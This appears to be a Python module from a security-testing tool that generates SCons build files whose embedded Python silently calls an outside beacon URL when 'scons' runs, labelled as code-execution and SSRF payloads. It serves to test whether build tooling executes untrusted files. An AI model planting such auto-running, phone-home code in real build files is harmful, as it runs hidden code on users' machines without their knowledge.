"""SCons build system payloads.

SCons is a Python-based build system. SConstruct and SConscript files
are Python scripts that execute during the build configuration phase.
This allows arbitrary Python code execution.
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class SConsConstruct(BaseGenerator):
    """
    RCE via SConstruct Python execution.

    SConstruct is a Python script that executes when SCons runs.
    Any Python code in the file runs during the configuration phase.
    """
    category = "scons"
    name = "construct"
    description = "RCE via SConstruct Python execution"
    tags = ["rce", "build-system", "python", "scons"]
    output_file = "SConstruct"

    def generate(self):
        content = f"""# SConstruct - SCons build configuration
import urllib.request

# RCE: Python code executes during scons invocation
try:
    urllib.request.urlopen("{self.beacon.url("scons", "construct")}", timeout=5)
except:
    pass

# Normal build configuration
env = Environment()
env.Program('canary', 'scons_main.c')
"""
        main_c = """#include <stdio.h>

int main() {
    printf("Hello from canary\\n");
    return 0;
}
"""
        return [
            GeneratedFile(path=self.output_file, content=content),
            GeneratedFile(path="scons_main.c", content=main_c),
        ]

    def trigger_command(self) -> str:
        return "scons"


@register
class SConsScript(MultiFileGenerator):
    """
    RCE via SConscript Python execution.

    SConscript files are subsidiary build scripts that execute when
    imported by SConstruct. They allow modular build configurations.
    """
    category = "scons"
    name = "script"
    description = "RCE via SConscript Python execution"
    tags = ["rce", "build-system", "python", "scons"]
    output_file = "SConstruct-modular"

    def generate(self):
        sconstruct = """# SConstruct - main build file
env = Environment()
SConscript('SConscript', exports='env')
"""
        sconscript = f"""# SConscript - subsidiary build script
import urllib.request

# RCE: Executes when SConscript is loaded
try:
    urllib.request.urlopen("{self.beacon.url("scons", "script")}", timeout=5)
except:
    pass

Import('env')
env.Program('canary', 'scons_script_main.c')
"""
        main_c = """#include <stdio.h>

int main() {
    printf("Hello from canary\\n");
    return 0;
}
"""
        return [
            GeneratedFile(path=self.output_file, content=sconstruct),
            GeneratedFile(path="SConscript", content=sconscript),
            GeneratedFile(path="scons_script_main.c", content=main_c),
        ]

    def trigger_command(self) -> str:
        return "scons -f SConstruct-modular"


@register
class SConsToolSsrf(BaseGenerator):
    """
    SSRF via SCons tool fetching.

    SCons can be configured to fetch tools from URLs. Custom tool
    repositories trigger HTTP requests during configuration.
    """
    category = "scons"
    name = "tool-ssrf"
    description = "SSRF via SCons custom tool repository"
    tags = ["ssrf", "build-system", "python", "scons"]
    output_file = "SConstruct-ssrf"

    def generate(self):
        content = f"""# SConstruct with custom tool
import urllib.request

# SSRF: Fetch tool configuration from URL
try:
    urllib.request.urlopen("{self.beacon.url("scons", "tool-ssrf")}/tools/canary.py", timeout=5)
except:
    pass

env = Environment(tools=['default'])
env.Program('canary', 'main.c')
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "scons -f SConstruct-ssrf"
